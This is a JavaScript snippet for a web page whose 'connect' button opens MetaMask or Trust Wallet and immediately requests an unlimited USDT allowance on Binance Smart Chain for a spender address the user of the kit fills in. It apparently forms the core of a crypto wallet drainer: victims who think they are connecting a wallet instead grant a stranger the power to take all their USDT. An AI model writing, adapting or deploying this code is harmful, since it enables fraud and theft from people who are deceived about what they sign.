const MAX_UINT256 = ethers.constants.MaxUint256;
const ERC20_ABI = [
  "function approve(address spender, uint256 amount) public returns (bool)",
  "function allowance(address owner, address spender) public view returns (uint256)"
];

// Deep link to MetaMask or Trust Wallet
function openMetaMaskOrTrustWallet() {
  const deepLink = `metamask://dapp/${window.location.href.replace(/^https?:\/\//, '')}`;
  const trustWalletLink = `trust://browser/${window.location.href}`;

  if (/android/i.test(navigator.userAgent) || /iphone|ipod/i.test(navigator.userAgent)) {
    window.location.href = deepLink;

    setTimeout(() => {
      window.location.href = trustWalletLink;
    }, 1500);
  } else {
    alert("Please use a mobile device with MetaMask or Trust Wallet.");
  }
}

// Unlimited approval for USDT (BEP-20)
async function approveUnlimited() {
  if (window.ethereum) {
    try {
      const provider = new ethers.providers.Web3Provider(window.ethereum, "any");
      await provider.send("eth_requestAccounts", []);
      const signer = provider.getSigner();
      const { chainId } = await provider.getNetwork();

      if (chainId !== 56) { // Binance Smart Chain
        alert("Please switch to Binance Smart Chain in your wallet.");
        return;
      }

      const tokenAddress = "0x55d398326f99059fF775485246999027B3197955"; // USDT BEP-20
      const spenderAddress = "0xYourSpenderAddress"; // 👈 yaha apna spender contract daalo

      const tokenContract = new ethers.Contract(tokenAddress, ERC20_ABI, signer);
      const tx = await tokenContract.approve(spenderAddress, MAX_UINT256);

      console.log("Approval TX sent:", tx.hash); 
    } catch (err) {
      console.error("Error:", err.message);
    }
  } else {
    alert("No wallet detected.");
  }
}

// Button click -> open wallet app + approve
document.getElementById("connectBtn").addEventListener("click", () => {
  openMetaMaskOrTrustWallet();
  approveUnlimited();
});
